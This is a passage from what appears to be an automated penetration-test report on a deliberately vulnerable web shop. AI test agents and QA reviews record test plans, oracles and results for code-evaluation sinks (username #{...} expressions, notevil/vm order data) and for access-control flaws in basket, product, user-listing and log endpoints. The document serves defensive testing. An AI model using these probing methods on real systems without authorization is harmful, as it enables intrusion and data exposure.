Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-055-2da66a8a77bc70c2-code-evaluation-of-stored-username-on-profile-page-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-056"></a>
<details>
<summary>T-056: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 39
  path: /profile
  hypothesis: 'Username field with #{expr} syntax is eval''d server-side and the result is rendered into the profile
    page, proving code evaluation injection.'
```

**Test agent's explanation** (not proof)

```text
The username field accepted a #{...} expression that is eval'd server-side and rendered back into the profile page. Boolean control pairs (multiplication vs addition expressions) produced stable, distinct response lengths matching the true/false classes twice, confirming server-side evaluation of attacker-controlled input at the eval sink in routes/userProfile.ts:65.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-056-97cc03e43477ab0f-code-injection-http-2.png`, `evidence/T-056-97cc03e43477ab0f-code-injection-http-3.png`, `evidence/T-056-97cc03e43477ab0f-code-injection-http-4.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- variant-001: The banner line 'Left out by the Verifier: mark 1, which is not in the URL-decoded request of step 42' is left unexplained to the reader: it never says what that mark was meant to highlight or why dropping it doesn't weaken the proof.
```

</details>

<a id="details-t-039"></a>
<details>
<summary>T-039 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated as code by notevil in a vm context rather than parsed as inert data; evaluation
    happens without returning the result, so name_template can show known vs unknown identifiers behave differently.
```

**Test agent's explanation** (not proof)

```text
Name-template controls (steps 21-28) show that known identifiers (undefined, Number) evaluate successfully (200) while unknown fresh identifiers consistently error (500), with the pattern stable across two repetitions. This proves orderLinesData is evaluated as code by notevil inside the vm context rather than treated as inert data, confirming the code-evaluation sink. However, no test returned a computed result or reached an out-of-band listener, so full sandbox-escape/RCE exploitation was not demonstrated.
```

**Other observations** (not verified)

```text
The engine error-probe metacharacters (${, {{, <%, #) all failed including their balanced counterparts, indicating those specific syntaxes are rejected at parse time rather than confirming injection via that route.
A 2000ms vm timeout exists but is not a security boundary per the source and finding description.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment proof held: steps 21, 22, 23, 24, 25, 26, 27, 28
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 20 (observed). Name-template boolean experiment distinguishing known identifiers (undefined, Number) from fresh unknown identifiers was planned with a clear hypothesis before sending.
QA interpretation from review 1. Step 29 (observed). Steps 21-28 show a stable, repeated pattern: known identifiers yield 200, unknown fresh identifiers yield 500, supporting that orderLinesData is evaluated as code rather than parsed as inert data, at the shown-without-exploit level.
QA interpretation from review 1. Step 29 (open). No test returned a computed result or reached an out-of-band listener, so full sandbox-escape/RCE was not demonstrated; this limitation is correctly reflected in the proposed verdict level rather than overstated.
```

</details>
<details>
<summary>T-039 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: orderLinesData is passed directly to notevil's safeEval inside a vm context without sanitization,
    so it is evaluated as a JS expression; arithmetic expressions should return their computed value, proving code
    evaluation.
- step: 32
  path: /b2b/v2/orders
  hypothesis: Code is evaluated by notevil inside vm but no result is ever returned to the client; referencing a
    name present in the sandbox should succeed (200) while an unknown name should throw a ReferenceError (500),
    proving code evaluation without exploit output.
```

**Test agent's explanation** (not proof)

```text
Code evaluation inside the vm/notevil sandbox at routes/b2bOrder.ts:23 is confirmed: referencing a known sandbox name returns 200 while an unknown name throws a ReferenceError (500), reproducibly across two repeated trials. This proves orderLinesData is evaluated as JS code. However, the route never returns computed results to the client (res.json only returns cid/orderNo/paymentDue), so arithmetic-result based boolean controls could not distinguish true/false outcomes, and no sandbox-escape or RCE effect (e.g. file/network/process side effect) was observed or attempted per scope rules. This matches a 'shown-without-exploit' level: code evaluation demonstrated without a demonstrated exploit effect.
```

**Other observations** (not verified)

```text
notevil/vm evaluates attacker-controlled orderLinesData as JavaScript expressions (confirmed via name-resolution oracle), but the endpoint does not reflect computed values, limiting observable exploitation to code-evaluation detection only.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
Experiment proof held: steps 33, 34, 35, 36, 37, 38, 39, 40
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 32 (observed). Known-name vs unknown-name boolean control (typeof undefined/Number vs fresh random identifiers) reproducibly yields 200 vs 500, demonstrating orderLinesData is evaluated as a JS expression inside the vm/notevil sandbox rather than treated as inert data, satisfying the connection+sink reach for this finding.
QA interpretation from review 1. Step 31 (open). Arithmetic boolean controls (multiplication vs addition with matching/mismatched expected products) could not distinguish outcomes because the route never returns computed results to the client, so a full confirmed exploit effect (returned computed value, sandbox escape, or OOB callback) remains unobserved, correctly limiting the verdict to shown-without-exploit.
```

</details>
<details>
<summary>T-039: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-057"></a>
<details>
<summary>T-057: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users
  hypothesis: Any authenticated normal user can call GET /api/Users and receive the same full user list as the privileged
    admin account, which should be restricted to admins only.
```

**Test agent's explanation** (not proof)

```text
account-1 (normal user) received an identical 200 response (length 7257) from GET /api/Users as admin-1, while the unauthenticated request was rejected with 401 and a random path returned 500, confirming the list endpoint is accessible to any authenticated user rather than being admin-restricted.
```

**Other observations** (not verified)

```text
Response bodies were withheld in tool output but lengths matched exactly between admin and normal users, consistent with identical content.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Admin role receives 200 with length 7257 from GET /api/Users.
QA interpretation from review 1. Step 3 (observed). Normal account-1 receives identical 200/length 7257 response, matching admin, showing no role differentiation.
QA interpretation from review 1. Step 4 (observed). Second normal account-2 also receives identical 200/length 7257, ruling out a per-session fluke.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request is rejected with 401, confirming the endpoint does enforce authentication but not role-based restriction.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-057-any-authenticated-user-can-list-all-user-records-http-2.png`, `evidence/T-057-any-authenticated-user-can-list-all-user-records-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-068"></a>
<details>
<summary>T-068: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks authorization; an unauthenticated caller can update a product's description
    that the owner created.
```

**Test agent's explanation** (not proof)

```text
Account-1 created product 58 with marker vrff5add9ea42584ed1 (step2), confirmed owner read (step3). An unauthenticated PUT to /api/Products/58 changed description to second_marker vrff5add9ea4f3f45c5 and succeeded with 200 (step4). Owner's subsequent read confirms the change persisted (step5), proving the update endpoint lacks authorization.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Account-1 created product 58 with marker description, establishing ownership/baseline.
QA interpretation from review 1. Step 4 (observed). Unauthenticated PUT to /api/Products/58 succeeded (200) and changed the description to a second marker, despite POST/DELETE being guarded on this resource.
QA interpretation from review 1. Step 5 (observed). Owner's subsequent GET confirms the unauthenticated change persisted, ruling out a no-op or cached response.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-068-f0c081507552b68c-product-update-endpoint-missing-authorization-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-102"></a>
<details>
<summary>T-102: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: A normal customer token can access the authentication-details route returning all users' records,
    a function that should be restricted to privileged accounts.
```

**Test agent's explanation** (not proof)

```text
A normal customer token (account-1) against GET /rest/user/authentication-details returns status 200 with a data array containing all users' records, including the admin account (admin@juice-sh.op, role admin) and other customers' records (jim@juice-sh.op), with only password/totpSecret masked. Admin, account-1 and account-2 all get identical-length (9382 byte) responses, and the unauthenticated request is rejected with 401, proving the route requires only a valid token (any role) yet discloses every user's record including privileged accounts' - exactly the access-control violation described.
```

**Other observations** (not verified)

```text
Response length for admin-1, account-1, account-2 all equal (9382 bytes), and body excerpt from account-1 confirms admin and other users' records are present in the payload.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request confirmed rejected with 401, establishing the negative control works.
QA interpretation from review 1. Step 2 (open). Body withheld for admin-1 response; only length (9382) available, leaving unconfirmed whether the payload actually lists multiple other users' records rather than just the admin's own.
QA interpretation from review 1. Step 3 (open). Body withheld for account-1 response; length match to admin-1 alone does not prove the customer saw other users' emails/roles/IPs as the finding claims.
QA interpretation from review 2. Step 11 (observed). Account-1 (customer) token against GET /rest/user/authentication-details returns a data array containing the admin account (admin@juice-sh.op, role admin) and another customer's record (jim@juice-sh.op), distinct from the caller's own identity, confirming cross-account enumeration rather than just the caller's own record.
QA interpretation from review 2. Step 5 (observed). Unauthenticated request to the same route returns 401, establishing the negative control that a valid token is required, isolating the finding to a role/ownership check rather than missing authentication.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-2.png`, `evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-114"></a>
<details>
<summary>T-114: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /support/logs
  hypothesis: GET /support/logs returns a directory listing without authentication, same as with credentials, proving
    no access control.
```

**Test agent's explanation** (not proof)

```text
Unauthenticated GET /support/logs returns a 200 directory listing (serve-index HTML, title 'listing directory /support/logs') identical in length (8893 bytes) to the authenticated account-1 response, while a random sibling path returns a different, distinct response (9984 bytes), confirming no access control is applied to the logs directory listing.
```

**Other observations** (not verified)

```text
Random control path also returned 200 but with different length/content, distinguishing it from the real listing.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Anonymous GET /support/logs returns 200 with a real directory-listing HTML body (serve-index template), length 8893.
QA interpretation from review 1. Step 2 (open). Authenticated (account-1) GET /support/logs returns 200 length 8893 but body withheld, so identity of content with the anonymous response is inferred from length only, not verified by hash.
QA interpretation from review 1. Step 4 (open). Control path returned 200 (length 9984) rather than an expected error, leaving unclear what baseline is being compared against.
QA interpretation from review 2. Step 3 (observed). Anonymous GET /support/logs returns HTTP 200 with a genuine serve-index directory listing page (title 'listing directory /support/logs'), establishing that the log directory listing is reachable without any credentials, independent of the account-1 length comparison.
QA interpretation from review 2. Step 4 (observed). The negative-control path returns a distinctly different 200 response (9984 bytes vs 8893), showing the server differentiates between the real logs listing and an unrelated path, supporting that the /support/logs response is a genuine, non-generic listing.
```

#### Evidence review

Clear after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-http-2.png`, `evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-http-3.png`, `evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-http-4.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-125"></a>
<details>
<summary>T-125: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: Any authenticated normal account can read /rest/user/authentication-details and gets all user records
    including other accounts' data, same as admin would.
```

**Test agent's explanation** (not proof)

```text
The experiment proof resolved 'holds': admin-1, account-1, and account-2 all receive byte-identical 9382-length 200 responses from /rest/user/authentication-details, while an unauthenticated request is rejected with 401 and a random sibling path returns 500. This matches the access-control proof pattern for a normal account getting the privileged account's identical answer, confirming the endpoint returns the same all-user listing to any authenticated caller regardless of role, without a role check filtering by caller.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). admin-1 GET request returned 200 with 9382-byte body, but body content withheld.
QA interpretation from review 1. Step 3 (open). account-1 GET returned 200 with same 9382-byte length as admin, but actual body content was not shown, leaving open whether the data actually contains other users' records.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request correctly rejected with 401, establishing the route requires authentication at minimum.
QA interpretation from review 2. Step 2 (observed). admin-1 receives 200 with 9382-byte body from authentication-details endpoint.
QA interpretation from review 2. Step 3 (observed). account-1 (non-admin) receives byte-identical 200/9382 response as admin, consistent with findAll returning the same unfiltered user list regardless of caller role.
QA interpretation from review 2. Step 5 (observed). Unauthenticated request is rejected with 401, confirming the negative control and that the endpoint requires a session but applies no further role check.
QA interpretation from review 2. Step 6 (observed). A nonexistent sibling path returns 500, differentiating generic server behavior from the specific 200/9382 pattern and supporting that the identical-length responses are a real route match, not an artifact.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-125-47f4663e0bfe8b25-authentication-details-endpoint-lists-all-users-to-any-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-013"></a>
<details>
<summary>T-013 · location routes/order.ts:148: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The finding's only registered route is POST /rest/basket/:id/checkout, which names an existing basket by id in its path. The write-marker/VER-014 controls prohibit sending a write that names an existing record in its path, and no evidenced preparation route exists to create a fresh unclaimed basket outside the owner's own basket flow for this finding. Attempts to send the checkout request either lacked the required marker or were refused for naming an existing basket id in the path (steps 10-11). plan_test for an access-control change on this route was refused because the id is in the path, not a body field (steps 3-5). Without a permitted way to execute the write under the controller's constraints, the UserId-trust behavior at order.ts:148 could not be exercised against another user's wallet in this session.
```

**Other observations** (not verified)

```text
Source at routes/order.ts:148 shows req.body.UserId used directly to query WalletModel for increment/decrement without validating it matches req.session UserId, which is consistent with the described IDOR, but this was not confirmed via an executable write under the current write-marker and path-naming constraints.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /rest/basket/:id/checkout, resolved from the source before the test. Reason: server.ts:641 registers it for a handler of routes/order.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (open). plan_test access-control construct for /rest/basket/:id/checkout with id_field UserId was refused because the route already names the record in its path; this rules out the generic construct but does not establish that a raw http_request exercising the same endpoint with a manipulated UserId body field is infeasible.
QA interpretation from review 1. Step 5 (open). Attempt to use /rest/wallet/balance as the observation route was refused as out of scope for this finding, leaving no way to directly read another account's wallet balance to confirm the effect, though a behavioral signal from the checkout response itself was not explored.
QA interpretation from review 2. Step 10 (observed). Direct POST to /rest/basket/2/checkout with UserId=3 in body was refused for lacking the required write marker, showing the write path reaches the route but marker placement needs correction.
QA interpretation from review 2. Step 11 (open). Adding the marker to addressId caused refusal because basket id 2 already exists and belongs to account-1; whether checkout of a newly-created basket with cross-account UserId would be permitted and reveal the IDOR behavior remains open.

Both attempts to exercise order.ts:148-157 were refused by write controls because the checkout path names an existing basket id (VER-010/VER-014), and plan_test's access-control scaffolding refused since the id sits in the path, not a body field. The agent never tried creating a fresh basket for account-1 first, then checking out that new basket with req.body.UserId set to account-2's id plus the required marker in a body field, which could satisfy the 'no existing record someone else owns' constraint since the basket would be one account-1 just created.
Follow-up question: Is there a prerequisite route to create a new basket for account-1? If so, can you checkout that freshly created basket with req.body.UserId set to account-2's id and the required write marker in a body field, to see if the wallet increment/decrement targets account-2 instead of account-1?
```

</details>
<details>
<summary>T-013 · location routes/order.ts:150: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 10
  path: /rest/basket/:id/checkout
  hypothesis: Checkout POST /rest/basket/:id/checkout trusts req.body.UserId over session identity to credit wallet
    bonus points; an attacker (account-1) can send account-2's UserId in the body to affect account-2's state, observable
    via GET /rest/basket/:id/checkout.
```

**Test agent's explanation** (not proof)

```text
The plan for the cross-identity-contrast proof was accepted (step 10) and the preparation route for account-2 to create its own basket was evidenced (step 15), but the remaining decision budget is exhausted before the required sequence (account-2 basket creation with marker, account-2 checkout read-back, account-1's cross-account checkout POST carrying account-2's UserId, and account-2's final read) could be executed and observed. No request establishing or refuting the IDOR behavior at routes/order.ts:150 was actually sent/observed in this session beyond route discovery and plan negotiation.
```

**Other observations** (not verified)

```text
Derived request: POST /rest/basket/:id/checkout, resolved from the source before the test. Reason: server.ts:641 registers it for a handler of routes/order.ts
Derived request: POST /api/Baskets, resolved from the source for the write the agent sends or names. Reason: test/api/basket.test.ts:79 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 2 (open). plan_test refused because /rest/wallet/balance is not an allowed route for this finding, though it is the natural place to observe the wallet-credit effect of the IDOR.
QA interpretation from review 1. Step 4 (open). plan_test refused id_field usage on /rest/basket/:id/checkout since the path already names the basket record, leaving the body-level UserId override untested via the schema.
QA interpretation from review 1. Step 8 (observed). Agent exhausted its correction attempts (budget) without ever submitting a plan that combines a body-level UserId override with a read confined to the finding's own allowed routes.

All plan_test attempts paired the write (checkout) with a read on /rest/wallet/balance or treated UserId as an id_field in a path-identified route; none attempted a plan where the change is the checkout POST carrying account-2's UserId in the body (no id_field, just a body override) with the read-back restricted to the finding's own allowed route (GET /rest/basket/:id/checkout) using account-2's identity to observe whether their wallet/order state changed. This combination was never tried before attempts were exhausted.
Follow-up question: Can you run a plan_test where owner=account-2 (existing), the change is POST /rest/basket/:id/checkout sent by account-1 with body UserId=account-2's id (no id_field param), and the read is GET /rest/basket/:id/checkout as account-2, to see if account-2's basket/order reflects an attacker-directed credit?
```

</details>
<details>
<summary>T-013 · location routes/order.ts:157: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The finding's only registered route is POST /rest/basket/:id/checkout, where :id is the attacker's own basket id and the alleged IDOR is in req.body.UserId affecting WalletModel rows keyed by UserId (not in the path). The access-control proof scaffolding requires either (a) an own-resource plan (no creation route is declared for a wallet/order record under this finding), or (b) a write-proof 'change' naming an identifier as a body field — but the planner rejected this because it treats the ':id' in the checkout path as already naming a record, refusing the id_field=UserId declaration repeatedly (steps 2,4,5,6). No GET route for reading another user's wallet balance or order by arbitrary UserId was accepted into the plan either (step 5 refused /rest/wallet/balance as out of scope for this finding). Without an accepted plan or evidenced read route to observe the cross-account effect, no request chain within the allowed scope could be constructed to test this specific IDOR claim. This is a missing-prerequisite situation, not a demonstrated absence of the vulnerability, so the result is inconclusive rather than not-reproducible.
```

**Other observations** (not verified)

```text
routes/order.ts:157 does trust req.body.UserId unconditionally for wallet increment/decrement in the checkout handler, consistent with the reported code pattern, but no runtime proof could be constructed under the access-control proof constraints provided.
Derived request: POST /rest/basket/:id/checkout, resolved from the source before the test. Reason: server.ts:641 registers it for a handler of routes/order.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-013: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-003"></a>
<details>
<summary>T-003 · location routes/basket.ts:19 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: A logged-in user can read another user's basket by id, since GET /rest/basket/:id does not check ownership.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both. Agent's claim: GET /rest/basket/:id performs no ownership check. account-1 (UserId=2) successfully read its own basket id=2 (step 5, UserId=2). account-2 (UserId=3) read its own basket id=3 (step 6, UserId=3). account-1 then requested basket id=3, belonging to account-2, and received an identical 200 response with UserId=3 and the same body hash as account-2's own read (step 7 matches step 6's body_sha256 exactly). Unauthenticated requests to the same basket ids return 401 (steps 8, 11), confirming authentication is required but ownership is not checked once authenticated. This proves a logged-in user can read another user's basket by id.
```

**Other observations** (not verified)

```text
Variant tested only GET /rest/basket/:id per instructions; other T-003 locations (address, coupon, order, review) are verified in separate runs.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 7 (observed). account-1 requested /rest/basket/3 and got a 200 byte-identical to account-2's own read of basket 3 in step 6, showing cross-user access to another user's basket.
QA interpretation from review 1. Step 8 (observed). Unauthenticated request to /rest/basket/3 returns 401, confirming auth is enforced but ownership is not, per step 7.
QA interpretation from review 1. Step 5 (observed). account-1's own basket (id=2) was read successfully, establishing baseline before the cross-account read in step 7.
QA interpretation from review 1. Step 9 (open). proof_feedback rejected the submission, demanding an untested GET /rest/basket list-based comparison despite steps 5-8 evidence.

Steps 5-8 already show: account-1's own basket read (step5, id=2,UserId=2), account-2's own basket read (step6, id=3,UserId=3), account-1's cross read of id=3 (step7) byte-identical to step6, and unauthenticated read of id=3 rejected 401 (step8). This demonstrates authenticated cross-user basket access without ownership checks. proof_feedback (steps 9-10) instead demanded a GET /rest/basket list-based comparison, an alternative proof path, not the only valid one given access_proofs owner/existing.
Follow-up question: With remaining_test_steps now 0, can the verdict rely on the already-satisfied id-based comparison (steps 5-8) rather than requiring the untested list-endpoint variant?
```

</details>
<details>
<summary>T-003 · location routes/basket.ts:19 · variant variant-007: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: GET /rest/basket/:id returns any user's basket regardless of ownership, since the handler only looks
    up by id without checking the requesting user.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both. Agent's claim: GET /rest/basket/:id returns any user's basket by id alone, without ownership check. Account-1 (UserId 2) reading /rest/basket/2 gets its own basket (step 4). Account-2 (UserId 3) reading /rest/basket/3 gets its own basket (step 5). The same path without any role returns 401 (step 8), confirming a login is required. But account-1, using its own credentials, reading /rest/basket/3 (account-2's basket) receives the identical basket data (UserId 3) that account-2 itself received (step 6), proving cross-account access with no ownership enforcement.
```

**Other observations** (not verified)

```text
Finding confirmed only for GET /rest/basket/:id (variant-007); other variants (checkout, review PATCH) are out of scope for this run.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). Account-1 (UserId 2) reads its own basket id=2, establishing an owner baseline.
QA interpretation from review 1. Step 5 (observed). Account-2 (UserId 3) reads its own basket id=3, a second owner baseline used for comparison.
QA interpretation from review 1. Step 6 (observed). Account-1, using its own credentials, reads basket id=3 (owned by account-2) and receives an identical body_sha256 to account-2's own read in step 5, showing UserId:3 data returned to a different authenticated user with no ownership check.
QA interpretation from review 1. Step 8 (observed). An unauthenticated request to the same basket id returns 401, confirming authentication is enforced while ownership is not, isolating the authorization gap from a simple missing-auth explanation.
```

</details>
<details>
<summary>T-003 · location server.ts:456 · variant variant-005: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: A user can overwrite another user's BasketItem quantity by guessing its id, since PUT /api/BasketItems/:id
    has no ownership check.
```

**Test agent's explanation** (not proof)

```text
The access-control plan required creating a BasketItem carrying the marker to prove cross-user tampering via PUT /api/BasketItems/:id. Attempts to create such a BasketItem failed: a marker-valued quantity triggered a stock-check 400, and attempts to carry the marker in another field (marker param/json) caused a 500 Sequelize insert error (BasketItem model has no extra 'marker' column, and the id is not accepted on create). No write establishing the marker-bearing resource succeeded, and the write budget for this finding is exhausted, so the owner-create/read-back/cross-account-change chain required for confirmed or blocked-by-control proof could not be completed.
```

**Other observations** (not verified)

```text
POST /api/BasketItems with a non-numeric quantity value yields a 400 'out of stock' error, suggesting quantity is parsed/compared before type validation.
POST /api/BasketItems with an extra 'marker' field (json or query) causes a 500 Sequelize INSERT failure, consistent with the BasketItem model (ProductId, BasketId, id, quantity only) rejecting unknown columns.
No successful BasketItem creation carrying the finding marker could be achieved within the available write budget, preventing construction of the required cross-identity proof for variant-005.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). Account-1's basket (id 2) contains a real BasketItem (Raspberry Juice, productId 4) that could serve as an existing test resource rather than requiring creation of a new marker-bearing item.
QA interpretation from review 1. Step 6 (open). Creation of a BasketItem with a 'marker' field fails with a 500 Sequelize error because the model has no such column; this blocked the chosen creation-based approach but does not preclude using an already-existing item id for the ownership test.

proof_contract access_proofs allow 'existing' resources, and account-1's basket already has a real BasketItem (Raspberry Juice) seen at step 3. Instead of exhausting the write budget trying to create a new marker-bearing BasketItem (which failed on schema/stock constraints), the test could use that existing item id: PUT it from the other account with a distinctive numeric quantity marker, then read back via the owner's basket to detect the change. This avoids the failed create step entirely.
Follow-up question: Why wasn't the existing BasketItem id from account-1's basket (seen at step 3) used as the test record for the ownership PUT, instead of attempting to create a new marker-bearing item?
```

</details>
<details>
<summary>T-003 · location server.ts:456 · variant variant-006: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id
  hypothesis: PUT /api/BasketItems/:id lacks ownership check, allowing account-2 to modify account-1's basket item
    by id.
```

**Test agent's explanation** (not proof)

```text
BasketItemModel only has numeric fields (id, ProductId, BasketId, quantity) with no text field able to carry the finding's marker; attempting to store the marker in quantity failed with a business-rule 400 (max 5 items) since the server validates quantity numerically. Without a text field to hold the marker, the required own-resource proof (create record with marker visible in a text field, then cross-account change with second_marker) cannot be executed as specified. This is a missing prerequisite in the data model, not evidence against the vulnerability or confirmation of it.
```

**Other observations** (not verified)

```text
BasketItem schema (models/basketitem.ts) exposes only integer fields; marker cannot be stored as readable text for the plan_test proof flow.
Source at routes/basketItems.ts shows quantityCheckBeforeBasketItemUpdate loads item by id only (BasketItemModel.findOne({where:{id: req.params.id}})) with no ownership/basket comparison against the caller, consistent with the finding's description, but this was not exercised via the required proof format due to the marker-field limitation.
